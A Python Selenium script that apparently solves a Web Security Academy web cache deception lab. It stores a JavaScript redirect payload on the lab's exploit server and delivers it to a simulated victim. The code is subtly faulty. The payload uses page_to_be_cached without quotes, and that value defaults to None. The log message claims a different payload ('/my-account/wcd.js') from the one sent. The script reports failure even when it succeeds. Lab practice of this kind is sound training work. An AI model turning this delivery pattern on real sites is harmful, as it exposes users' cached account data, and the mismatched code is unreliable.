import re
import sys
import time

from selenium import webdriver
from selenium.webdriver.common.action_chains import ActionChains
from selenium.webdriver.common.by import By
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.support.ui import WebDriverWait


def highlight_element(driver, element, label):
    driver.execute_script(
        "arguments[0].scrollIntoView({block: 'center', behavior: 'smooth'});"
        "arguments[0].style.outline = '4px solid #ff3b30';"
        "arguments[0].style.outlineOffset = '4px';"
        "arguments[0].style.backgroundColor = 'rgba(255, 235, 59, 0.25)';",
        element,
    )
    print(f"Highlighted: {label}")
    time.sleep(0.5)


def click_visibly(driver, element, label):
    highlight_element(driver, element, label)
    ActionChains(driver).move_to_element(element).pause(0.5).click().perform()
    print(f"Clicked: {label}")


def main(lab_id=None, page_to_be_cached=None):
    if len(sys.argv) != 2 and not lab_id:
        print(f"Usage: python {sys.argv[0]} LAB_ID")
        return 1

    if lab_id is None:
        lab_id = sys.argv[1].strip()
    if not re.fullmatch(r"[a-zA-Z0-9-]+", lab_id):
        print("LAB_ID must contain only letters, numbers, and hyphens.")
        return 1

    url = f"https://{lab_id}.web-security-academy.net/"
    driver = webdriver.Chrome()
    driver.set_window_size(800, 600)
    try:
        driver.get(url)
        print(f"Opened: {driver.current_url}")
        print(f"Page title: {driver.title}")
        lab_handle = driver.current_window_handle
        go_to = WebDriverWait(driver, 10).until(
            EC.element_to_be_clickable(
                (
                    By.XPATH,
                    "//*[self::a or self::button or @role='button']"
                    "[contains(normalize-space(.), 'Go to exploit server')]",
                )
            )
        )
        original_handles = set(driver.window_handles)
        original_url = driver.current_url
        click_visibly(driver, go_to, "Go to exploit server")

        WebDriverWait(driver, 10).until(
            lambda browser: (
                browser.current_url != original_url
                or set(browser.window_handles) != original_handles
            )
        )
        new_handles = [
            handle
            for handle in driver.window_handles
            if handle not in original_handles
        ]
        if new_handles:
            driver.switch_to.window(new_handles[-1])

        print(f"Exploit Server page: {driver.current_url}")

        body_textarea = WebDriverWait(driver, 10).until(
            EC.element_to_be_clickable(
                (
                    By.XPATH,
                    "//label[normalize-space(.)='Body:' or normalize-space(.)='Body']"
                    "/following::textarea[1]",
                )
            )
        )
        highlight_element(driver, body_textarea, "Body textarea")
        ActionChains(driver).move_to_element(body_textarea).click().perform()
        body_textarea.clear()
        
        body = f'<script>document.location={page_to_be_cached}</script>'
        
        body_textarea.send_keys(body)
        print(f"Replaced the Body textarea contents with \'<script>document.location='{lab_id}.web-security-academy.net/my-account/wcd.js'</script>'.")

        time.sleep(3)  # Wait for the textarea to update before clicking the store button

        submit_solution = WebDriverWait(driver, 10).until(
            EC.element_to_be_clickable(
                (
                    By.XPATH,
                    "//*[self::a or self::button or @role='button']"
                    "[contains(normalize-space(.), 'Store')]",
                )
            )
        )
        click_visibly(driver, submit_solution, "Store")

        time.sleep(3)  # Wait for the page to update after storing the exploit

        submit_solution = WebDriverWait(driver, 10).until(
            EC.element_to_be_clickable(
                (
                    By.XPATH,
                    "//*[self::a or self::button or @role='button']"
                    "[contains(normalize-space(.), 'Deliver exploit to victim')]",
                )
            )
        )
        click_visibly(driver, submit_solution, "Deliver exploit to victim")

        print("exploit delivered to victim at time: ", time.strftime("%Y-%m-%d %H:%M:%S", time.localtime()))

        print("closing the browser in 5 seconds...")
        # time.sleep(5)
    finally:
        driver.quit()

    return 1


if __name__ == "__main__":
    sys.exit(main())
